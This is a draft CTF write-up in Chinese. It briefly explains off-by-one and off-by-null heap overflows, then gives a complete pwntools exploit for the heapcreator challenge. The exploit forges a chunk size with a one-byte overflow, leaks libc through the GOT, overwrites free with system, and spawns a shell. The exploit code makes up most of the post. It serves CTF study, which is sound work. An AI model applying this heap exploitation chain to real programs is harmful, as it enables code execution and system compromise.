---
title: Off by xxx
published: 2026-06-04
description: "Off by one & off by null(施工中) ... "
tags: ["ctfwp", "heap"]
category: ctf
draft: true
---

aaaaaaaaaaa


**Off by one 和 Off by null** 都是一种发生在程序中的非预期函数功能，指非预期的溢出一个字节,或者非预期溢出 `\x00` 这个字节。利用其手法，涉及 libc malloc这个手法的前向合并和后向合并


本质上都是通过多溢出的字节修改 chunk 块的`size`或`prev_inuse`位，来使得chunk在被释放时候发生重叠覆盖，从而获取可控制的非法内存 

## 例题 BUU-hitcontraining_heapcreator


```python
from pwn import *

file = "./pwn_patched"
host = "127.0.0.1"
port = 1234

is_remote = False

context.log_level = "debug"
context.binary = file

if is_remote:
    p = remote(host, port)
else:
    p = process(file)

elf = ELF(file)
rop = ROP(elf)
libc = ELF("./libc-2.23.so")

def menu(index: int):
    global p
    
    p.recvuntil(b"Your choice :")
    p.sendline(str(index).encode())

def create(size: int, content: bytes):
    global p

    menu(1)

    p.recvuntil(b"Size of Heap : ")
    p.sendline(str(size).encode())
    
    p.recvuntil(b"Content of heap:")
    p.send(content)

def show(index: int) -> bytes:
    global p

    menu(3)
    p.recvuntil(b"Index :")
    p.sendline(str(index).encode())

    p.recvuntil(b"Content : ")
    content = u64(p.recvuntil(b"\n",drop=True).ljust(0x8,b'\x00'))
    return content

def delete(index: int):
    global p

    menu(4)
    
    p.recvuntil(b"Index :")
    p.sendline(str(index).encode())


def edit(index: int, content: bytes):
    global p

    menu(2)

    p.recvuntil(b"Index :")
    p.sendline(str(index).encode())

    p.recvuntil(b"Content of heap : ")
    p.send(content)

create(0x18, b'aaaa') # chunk1:0x20 chunk2:0x20
create(0x20, b'aaaa') # chunk3:0x20 chunk4:0x30
create(0x20, b'aaaa') # chunk5:0x20 chunk6:0x30

raw_input(f"已经申请完空间 pwndbg -p {p.pid}")

payload = cyclic(0x18) + p8(0x71)

edit(0, payload)

raw_input(f"one by off")

delete(1)

payload = flat(
    {
        0x50: [
            p64(0x20),
            p64(elf.got["puts"])
        ]
    },
    filler = b"\x00"
)

create(0x60,payload)

puts_addr = show(2)

log.info(f"puts_addr -->{hex(puts_addr)}")

libc.address = puts_addr - libc.symbols["puts"]
system_addr = libc.symbols["system"]

payload = flat(
    {
        0x50: [
            p64(0x20),
            p64(elf.got["free"])
        ]
    },
    filler = b"\x00"
)

edit(1,payload)
edit(2,p64(system_addr))
edit(0,b'/bin/sh\x00')

delete(0) 
p.interactive()
```





